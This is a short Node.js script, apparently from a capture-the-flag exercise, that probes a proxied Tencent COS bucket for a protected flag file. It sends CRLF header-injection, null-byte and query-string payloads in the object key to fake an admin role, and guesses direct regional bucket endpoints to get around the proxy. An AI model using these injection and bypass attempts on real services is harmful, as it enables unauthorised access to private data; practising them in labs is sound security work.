import { req, login } from './cli.mjs';
import dns from 'node:dns/promises';

const u = await login('u6677', 'Passw0rd!');
const sid = u.sid;

console.log('=== full headers: 403 flag-part2.txt ===');
const r1 = await req('/cos/blog-assets-1250000000/flag-part2.txt', { sid });
console.log(r1.status);
for (const [k, v] of Object.entries(r1.headers)) console.log('  ', k, '=', v);
console.log('BODY:', r1.text);

console.log('\n=== full headers: 404 nokey ===');
const r2 = await req('/cos/blog-assets-1250000000/nope.txt', { sid });
console.log(r2.status);
for (const [k, v] of Object.entries(r2.headers)) console.log('  ', k, '=', v);
console.log('BODY:', r2.text);

console.log('\n=== CRLF / header injection in key ===');
const inj = [
  'flag-part2.txt%0d%0aX-User-Role:%20admin',
  'flag-part2.txt%0aX-Role:%20admin',
  'flag-part2.txt%0d%0a%0d%0a',
  'flag-part2.txt?role=admin',
  'flag-part2.txt%23',
  'flag-part2.txt%00.txt',
];
for (const k of inj) {
  const r = await req('/cos/blog-assets-1250000000/' + k, { sid });
  const code = (r.text.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1];
  console.log(String(r.status).padEnd(4), (code || '-').padEnd(14), k);
}

console.log('\n=== direct COS endpoint guess ===');
const regions = ['ap-guangzhou', 'ap-shanghai', 'ap-beijing', 'ap-chengdu', 'ap-nanjing', 'ap-hongkong', 'ap-singapore', 'ap-chongqing', 'na-ashburn', 'eu-frankfurt'];
for (const reg of regions) {
  const host = `blog-assets-1250000000.cos.${reg}.myqcloud.com`;
  try {
    const r = await fetch('https://' + host + '/flag-part2.txt', { method: 'GET' });
    const t = await r.text();
    console.log(host, '=>', r.status, t.replace(/\s+/g, ' ').slice(0, 160));
  } catch (e) {
    console.log(host, '=> ERR', e.code || e.message);
  }
}
